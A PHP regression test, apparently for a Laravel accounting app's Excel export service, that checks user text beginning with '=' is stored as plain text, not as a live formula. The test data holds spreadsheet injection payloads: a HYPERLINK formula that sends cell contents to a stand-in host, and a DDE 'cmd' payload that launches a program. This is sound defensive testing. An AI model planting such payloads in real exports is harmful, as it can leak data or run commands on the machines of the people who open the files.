<?php

namespace Tests\Smoke;

use PhpOffice\PhpSpreadsheet\Cell\DataType;
use PhpOffice\PhpSpreadsheet\IOFactory;
use PhpOffice\PhpSpreadsheet\Spreadsheet;
use Tests\TestCase;
use Workdo\DoubleEntry\Services\AccountingReportExcelExportService;

/**
 * Release fix S1: text typed by users that starts with "=" is written to Excel exports as text, never as a formula.
 * Numbers stay numbers. Covers the shared finance export service and any other sheet built with PhpSpreadsheet.
 */
class ExcelFormulaInjectionTest extends TestCase
{
    private const PAYLOAD = '=HYPERLINK("https://example.invalid/?"&A1,"Open")';

    public function test_the_shared_export_writes_formula_text_as_text(): void
    {
        $file = app(AccountingReportExcelExportService::class)->create('=1+1 Title', ['Customer' => self::PAYLOAD], ['=SUM(A1:A2)', 'Amount'],
            [[self::PAYLOAD, 125.5], ['=cmd|\' /C calc\'!A0', '-7'], ['Plain name', 0]], ['B']);
        $sheet = IOFactory::load($file)->getActiveSheet();
        @unlink($file);

        $cells = [];
        foreach ($sheet->getRowIterator() as $row) {
            foreach ($row->getCellIterator() as $cell) {
                if ($cell->getValue() !== null && $cell->getValue() !== '') {
                    $cells[$cell->getCoordinate()] = [$cell->getDataType(), $cell->getValue()];
                }
            }
        }
        foreach ($cells as $coordinate => [$type, $value]) {
            $this->assertNotSame(DataType::TYPE_FORMULA, $type, "$coordinate must not be a formula");
        }
        $this->assertContains([DataType::TYPE_STRING, self::PAYLOAD], $cells, 'the text is kept as typed');
        $this->assertContains([DataType::TYPE_NUMERIC, 125.5], $cells, 'numbers stay numbers');
        $this->assertContains([DataType::TYPE_NUMERIC, -7], $cells, 'numeric text stays a number');
        $this->assertContains([DataType::TYPE_NUMERIC, 0], $cells);
    }

    public function test_any_sheet_built_in_the_app_binds_formula_text_as_text(): void
    {
        $sheet = (new Spreadsheet())->getActiveSheet();
        $sheet->setCellValue('A1', self::PAYLOAD);
        $sheet->fromArray([['=2+2', 3]], null, 'A2');
        $this->assertSame(DataType::TYPE_STRING, $sheet->getCell('A1')->getDataType());
        $this->assertSame(DataType::TYPE_STRING, $sheet->getCell('A2')->getDataType());
        $this->assertSame(DataType::TYPE_NUMERIC, $sheet->getCell('B2')->getDataType());
    }
}
